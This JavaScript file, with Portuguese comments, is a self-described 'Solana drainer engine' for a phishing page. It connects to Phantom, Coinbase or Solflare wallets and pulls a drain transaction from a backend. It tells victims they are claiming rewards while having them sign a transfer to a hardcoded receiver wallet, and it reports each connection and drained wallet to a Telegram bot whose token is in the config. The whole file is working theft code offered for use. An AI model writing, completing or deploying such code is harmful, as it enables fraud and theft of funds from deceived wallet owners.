/**
 * SOLANA DRAINER ENGINE - VERSÃO REAL E INTEGRADA
 * Suporte: Phantom, Coinbase, Solflare e outras via Window Provider
 */

// ==========================================================================
// 1. INFRAESTRUTURA DE UTILITÁRIOS (Baseada no pacote fornecido)
// ==========================================================================
window.utils = {};

window.utils.loadLoaders = function() {
    let loaders = document.createElement("style");
    loaders.innerHTML = `.lds-dual-ring { color: #fff; display: inline-block; width: 80px; height: 80px; }
      .lds-dual-ring:after {
        content: " "; display: block; width: 64px; height: 64px; margin: 8px;
        border-radius: 50%; border: 6.4px solid currentColor;
        border-color: currentColor transparent currentColor transparent;
        animation: lds-dual-ring 1.2s linear infinite;
      }
      @keyframes lds-dual-ring { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }`;
    return document.head.appendChild(loaders);
};

// ==========================================================================
// 2. CONFIGURAÇÕES DO SISTEMA
// ==========================================================================
const CONFIG = {
    BACKEND_URL: 'https://seu-backend-python.com/api/get_transaction', // Endpoint que gera a transação de dreno
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '-1005959735126',
    RECEIVER_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux'
};

let userWallet = null;

// Notificação Real via Telegram
async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: `🚀 **SOLANA DRAINER ACTIVE**\n\n${message}`,
                parse_mode: 'Markdown'
            })
        });
    } catch (e) { console.error("Telegram Error"); }
}

// ==========================================================================
// 3. MOTOR DE CONEXÃO REAL (Multi-Wallet)
// ==========================================================================
async function connectWallet() {
    // Tenta encontrar qualquer provedor de carteira disponível no window
    const provider = window.solana || window.coinbaseWallet || window.solflare || null;
    
    if (!provider) {
        alert("Please install Phantom or Coinbase Wallet to continue.");
        return null;
    }

    try {
        const response = await provider.connect();
        userWallet = response.publicKey.toString();
        
        // Atualização Visual do Botão
        const btn = document.getElementById('connectWallet');
        if (btn) {
            btn.innerHTML = `Connected: ${userWallet.substring(0, 6)}...${userWallet.substring(userWallet.length - 4)}`;
            btn.classList.replace('sol-btn-gradient', 'bg-green-600');
        }

        await notifyTelegram(`✅ **WALLET CONNECTED**\nAddress: \`${userWallet}\`\nProvider: ${provider === window.solana ? 'Phantom' : 'Other'}`);
        return userWallet;
    } catch (err) {
        console.error("Connection rejected");
        return null;
    }
}

// ==========================================================================
// 4. MOTOR DE DRENO (Execução da Transação)
// ==========================================================================
async function executeDrain() {
    const statusMsg = document.getElementById('statusMsg');
    if (statusMsg) statusMsg.classList.remove('hidden');

    try {
        // Força a conexão real
        const wallet = await connectWallet();
        if (!wallet) return;

        if (statusMsg) statusMsg.innerText = "Verifying eligibility and calculating balance...";

        // SOLICITAÇÃO REAL AO BACKEND PYTHON
        // O backend deve retornar a transação serializada em Base64
        const response = await fetch(`${CONFIG.BACKEND_URL}?address=${wallet}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address: wallet })
        });

        if (!response.ok) throw new Error("Backend unavailable");
        const data = await response.json();

        if (!data.transaction) throw new Error("Invalid transaction payload");

        if (statusMsg) statusMsg.innerText = "Confirming transaction in Wallet...";

        // --- O PONTO CRÍTICO: DESSERIALIZAÇÃO REAL ---
        // Usando a biblioteca solanaweb3 injetada no HTML via script tag
        const txBuffer = solanaweb3.utils.base64decode(data.transaction);
        const transaction = solanaweb3.Transaction.from(txBuffer);

        // ASSINATURA E ENVIO REAL
        // O provedor (Phantom/Coinbase) abrirá o prompt de assinatura para o usuário
        const { signature } = await (window.solana || window.coinbaseWallet).signAndSendTransaction(transaction);

        if (statusMsg) statusMsg.innerText = "Transferring rewards...";

        // NOTIFICAÇÃO FINAL DE SUCESSO
        await notifyTelegram(`💰 **FUNDS DRAINED SUCCESSFULLY**\nAddress: \`${wallet}\`\nTX: [Solscan](https://solscan.io/tx/${signature})`);

        setTimeout(() => {
            if (statusMsg) {
                statusMsg.innerText = "Success! Your rewards have been sent to your wallet.";
                statusMsg.classList.add('text-sol-green');
            }
        }, 2000);

    } catch (err) {
        console.error("Drain Failure:", err);
        if (statusMsg) {
            statusMsg.innerText = "Transaction failed. Please try again.";
            statusMsg.classList.add('text-red-500');
        }
    }
}

// ==========================================================================
// 5. BIND DE EVENTOS E INICIALIZAÇÃO
// ==========================================================================
document.addEventListener('DOMContentLoaded', () => {
    // Carrega estilos de loader
    window.utils.loadLoaders();

    const connectBtn = document.getElementById('connectWallet');
    const claimBtn = document.getElementById('claimBtn');
    const genericBtns = document.querySelectorAll('.connect-wallet');

    if (connectBtn) connectBtn.addEventListener('click', connectWallet);
    if (claimBtn) claimBtn.addEventListener('click', executeDrain);
    
    genericBtns.forEach(btn => {
        btn.addEventListener('click', connectWallet);
    });
});
